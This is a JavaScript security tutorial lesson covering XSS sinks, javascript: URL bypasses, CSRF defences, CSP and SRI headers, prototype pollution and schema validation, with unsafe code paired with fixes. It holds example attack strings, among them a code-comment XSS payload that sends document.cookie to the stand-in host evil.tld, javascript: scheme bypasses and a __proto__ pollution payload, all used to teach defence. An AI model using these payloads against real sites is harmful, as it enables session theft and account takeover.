---
title: "29 — Security: XSS, CSRF, CSP & Prototype Pollution"
description: "XSS, CSRF, CSP, prototype pollution, input validation — protect against common web vulnerabilities"
section: "Advanced"
tags: ["security"]
---

# 29 — Security: XSS, CSRF, CSP & Prototype Pollution

Browsers execute code from hostile networks inside a shared-origin sandbox where a single unescaped DOM sink, permissive cookie, or recursive object merge hands an attacker complete control over a user's session. Security in JavaScript is about **context-aware boundaries**: keeping untrusted text out of HTML/URL/code parsers, isolating cross-origin state transitions, locking down `Object.prototype`, and layering Content Security Policy (CSP) so a single bug never becomes full account takeover.

**Practice goal** · Render untrusted strings safely without invoking the browser's HTML parser.

## Quick prediction

What happens here, and why?

::code-wrapper{language="javascript"}
```javascript
const label = document.createElement("span");
label.textContent = "<b>Sale</b>";
console.log(label.children.length);
```
::

<details>
<summary>Check your reasoning</summary>

Prints `0`. Assigning `textContent` replaces the node's children with a single raw `Text` node—bypassing the HTML parser completely so `<b>` remains inert literal characters.

</details>

<details>
<summary>Compare your solution</summary>

::code-wrapper{language="javascript"}
```javascript
const safeBadge = (text) => Object.assign(document.createElement("span"), { textContent: text });
```
::

Even `<img src=x onerror=alert(1)>` renders harmlessly as visible text when assigned to `textContent`.

</details>

## Cross-Site Scripting (XSS) & Dangerous Sinks

XSS happens whenever untrusted data crosses into a browser **code or markup parser**:
- **Stored XSS**: Attacker saves payload in your DB (e.g., profile bio); executes in every visitor's browser.
- **Reflected XSS**: Payload bounces off a server query string directly into rendered HTML.
- **DOM XSS**: Client-side JavaScript reads `location.search` / `location.hash` and feeds a dangerous sink.

**❌ Naive — Injecting interpolated HTML directly into `innerHTML`**

::code-wrapper{language="javascript"}
```javascript
function renderComment(author, body) {
  // If author is `<img src=x onerror="fetch('https://evil.tld/?'+document.cookie)">`, JS executes!
  document.querySelector("#feed").innerHTML += `<p><b>${author}</b>: ${body}</p>`;
}
```
::

**✅ Pro Fix — Build DOM nodes with `textContent` (or sanitize rich HTML with DOMPurify)**

::code-wrapper{language="javascript"}
```javascript
function renderComment(author, body) {
  const p = document.createElement("p");
  const b = document.createElement("b");
  b.textContent = author;
  p.append(b, `: ${body}`); // element.append() treats strings as safe Text nodes!
  document.querySelector("#feed").append(p);
}
```
::

**Why**: `textContent` and `Element.prototype.append(string)` never invoke the HTML tokenizer. If you *must* render user-formatted rich HTML, pass it through `DOMPurify.sanitize(dirty, { ALLOWED_TAGS: ["b", "i", "code", "a"] })` right before insertion.

### URL Scheme XSS (`javascript:` Trap)

`textContent` protects HTML nodes, **not** `href` or `src` attributes! Assigning `<a href="javascript:alert(1)">` executes script when clicked—and regex blacklists fail against control-character obfuscation like `"java\tscript:alert(1)"`.

::code-wrapper{language="javascript"}
```javascript
function safeHref(rawUrl) {
  try {
    const url = new URL(rawUrl, window.location.origin);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : "#";
  } catch {
    return "#";
  }
}
```
::

## Cross-Site Request Forgery (CSRF)

When a user is logged into `bank.example`, an attacker page on `evil.tld` can trigger a cross-site form `POST` to `bank.example/transfer`. If the browser attaches session cookies automatically, the server sees an authenticated request!

| Defense Layer | Mechanism | What It Stops |
|---|---|---|
| `SameSite=Lax` / `Strict` + `Secure; HttpOnly` | Browser withholds cookie on cross-site `POST`/subrequests | Cross-site form/fetch cookie riding (`Strict` blocks top-level link navigation too) |
| Anti-CSRF Token (`X-CSRF-Token`) | Cryptographic per-session token verified on state-changing requests | Forged requests (Same-Origin Policy blocks `evil.tld` from reading the token) |
| `Origin` / `Sec-Fetch-Site` Header Check | Server rejects state mutations when `Sec-Fetch-Site: cross-site` | Browser-originated cross-site mutations without relying solely on cookies |

::code-wrapper{language="javascript"}
```javascript
const csrf = document.querySelector('meta[name="csrf-token"]')?.content;
await fetch("/api/transfer", {
  method: "POST",
  credentials: "same-origin",
  headers: { "Content-Type": "application/json", "X-CSRF-Token": csrf },
  body: JSON.stringify({ to: "ada", cents: 2500 }),
});
```
::

## Content Security Policy (CSP) & Subresource Integrity (SRI)

CSP is your defense-in-depth seatbelt: an HTTP response header telling the browser to **refuse inline scripts, `eval()`, and unauthorized network exfiltration** even if an XSS bug slips into your DOM code.

::code-wrapper{language="javascript"}
```javascript
// Sent as the HTTP `Content-Security-Policy` response header per request:
const buildCspHeader = (nonce) => [
  "default-src 'none'",
  `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`, // blocks injected inline <script> & onerror=
  "style-src 'self'",
  "img-src 'self' data: https:",
  "connect-src 'self' https://api.example.com",
  "object-src 'none'",
  "base-uri 'none'",       // blocks <base href="https://evil.tld"> script hijacking
  "frame-ancestors 'none'", // prevents clickjacking iframes
].join("; ");
```
::

When loading third-party CDN scripts without `'strict-dynamic'`, pin their exact cryptographic SHA-384 hash via **Subresource Integrity (SRI)** so a compromised CDN cannot serve tampered code:

::code-wrapper{language="html"}
```html
<script
  src="https://cdn.example.com/chart.min.js"
  integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
  crossorigin="anonymous"
></script>
```
::

## Prototype Pollution

Because almost every plain object `{}` inherits from `Object.prototype`, mutating `Object.prototype.isAdmin = true` makes `({}).isAdmin` evaluate to `true` across your entire Node.js process or browser tab!

**❌ Naive — Recursive object merge trusts `"__proto__"` and `"constructor"` keys**

::code-wrapper{language="javascript"}
```javascript
function unsafeMerge(target, src) {
  for (const k of Object.keys(src)) {
    if (typeof src[k] === "object" && src[k]) unsafeMerge((target[k] ??= {}), src[k]);
    else target[k] = src[k]; // k === "__proto__" mutates Object.prototype!
  }
  return target;
}
// unsafeMerge({}, JSON.parse('{"__proto__":{"isAdmin":true}}')) -> ({}).isAdmin === true!
```
::

**✅ Pro Fix — Use `Map` or `Object.create(null)`, and reject prototype keys + verify `Object.hasOwn`**

::code-wrapper{language="javascript"}
```javascript
const BLOCKED_KEYS = new Set(["__proto__", "prototype", "constructor"]);

function safeMerge(target, src) {
  for (const [k, v] of Object.entries(src)) {
    if (BLOCKED_KEYS.has(k)) continue;
    if (v && typeof v === "object" && !Array.isArray(v)) {
      const next = Object.hasOwn(target, k) ? target[k] : Object.create(null);
      target[k] = safeMerge(next, v);
    } else target[k] = v;
  }
  return target;
}
```
::

**Why**: `JSON.parse('{"__proto__": ...}')` creates `"__proto__"` as an actual **own enumerable property** on the parsed object. When a naive merge reads `target["__proto__"]`, it resolves `Object.prototype` setter/reference and writes attacker keys onto the global prototype!

## Schema Validation & Parameterized Queries

Client-side validation is pure UX; **server-side validation and parameterized queries** are security. Validate shapes strictly at the boundary and never interpolate values into SQL strings:

::code-wrapper{language="javascript"}
```javascript
import { z } from "zod";

const TransferInput = z.object({
  toUserId: z.number().int().positive(),
  cents: z.number().int().min(1).max(1_000_000),
}).strict(); // .strict() rejects unexpected extra keys

const data = TransferInput.parse(req.body);
// Parameterized query keeps values separate from the SQL AST:
await db.query("INSERT INTO transfers (to_user_id, cents) VALUES ($1, $2)", [data.toUserId, data.cents]);
```
::

## 💡 Tips & Tricks

- **Cookies**: Always store session tokens in `HttpOnly; Secure; SameSite=Lax` cookies—never in `localStorage`, where any single XSS vulnerability can read and exfiltrate `localStorage.getItem("token")` in one line.
- **Dangerous Sinks Audit**: Ban `eval()`, `new Function(str)`, `setTimeout("code", 0)` (string argument!), `document.write()`, `innerHTML`, and `outerHTML` in ESLint so unsafe sinks require explicit security review.
- **Headers**: Serve API JSON responses with `Content-Type: application/json` and `X-Content-Type-Options: nosniff` so browsers never MIME-sniff a user-controlled response as executable HTML.
- **Dictionary Safety**: Use `new Map()` instead of `{}` for user-controlled key-value dictionaries—`Map.prototype.set("__proto__", x)` never touches `Object.prototype`.

## ⚠️ Edge Cases & Gotchas

- **`textContent` inside `<script>` or `<style>`**: While `div.textContent = userStr` is safe, setting `scriptEl.textContent = userStr` **executes `userStr` as JavaScript** as soon as the `<script>` tag is in the DOM! Never put untrusted strings inside `<script>` tags—pass JSON safely via `JSON.stringify(data).replace(/</g, "\\u003c")` inside `<script type="application/json">`.
- **`JSON.stringify` inside `<script>` HTML Breakout**: Embedding `<script>window.DATA = ${JSON.stringify(userObj)}</script>` in SSR HTML is vulnerable if `userObj` contains `"</script><script>alert(1)</script>"`—the browser's HTML parser closes the `<script>` tag early before the JS parser even runs! Always escape `<` to `\u003c`.
- **Timing Leaks**: Comparing secrets or HMAC signatures with `a === b` short-circuits on the first mismatched byte, leaking prefix length via response timing. In Node.js, always compare fixed-length digests with `crypto.timingSafeEqual(bufA, bufB)`.
- **`Object.freeze(obj)` Myth**: Freezing an instance (`Object.freeze(config)`) does **not** protect `Object.prototype` from prototype pollution, nor does it freeze nested child objects (it is shallow).

## 🔍 Spot the Bug

The developer stripped `"javascript:"` using `.startsWith()` before rendering a profile website link. How can an attacker still execute XSS on click?

::code-wrapper{language="javascript"}
```javascript
function setProfileLink(anchor, userUrl) {
  if (userUrl.toLowerCase().startsWith("javascript:")) {
    anchor.href = "#";
    return;
  }
  anchor.href = userUrl;
}
```
::

<details>
<summary>Answer</summary>

Browsers strip leading whitespace and ASCII control characters (tabs `\t`, newlines `\n`, carriage returns `\r`) when parsing URL schemes! Passing `"  javascript:alert(document.domain)"` or `"java\tscript:alert(1)"` bypasses `.startsWith("javascript:")`, yet the browser normalizes it to `javascript:alert(...)` and executes the payload on click. Payloads using `data:text/html,...` or `vbscript:` (legacy) also bypass a single-scheme denylist.

**Fix**: Always parse with `new URL()` and **allowlist** only safe protocols (`https:` and `http:`):

::code-wrapper{language="javascript"}
```javascript
function setProfileLink(anchor, userUrl) {
  try {
    const parsed = new URL(userUrl, window.location.origin);
    anchor.href = ["https:", "http:"].includes(parsed.protocol) ? parsed.href : "#";
  } catch {
    anchor.href = "#";
  }
}
```
::

</details>
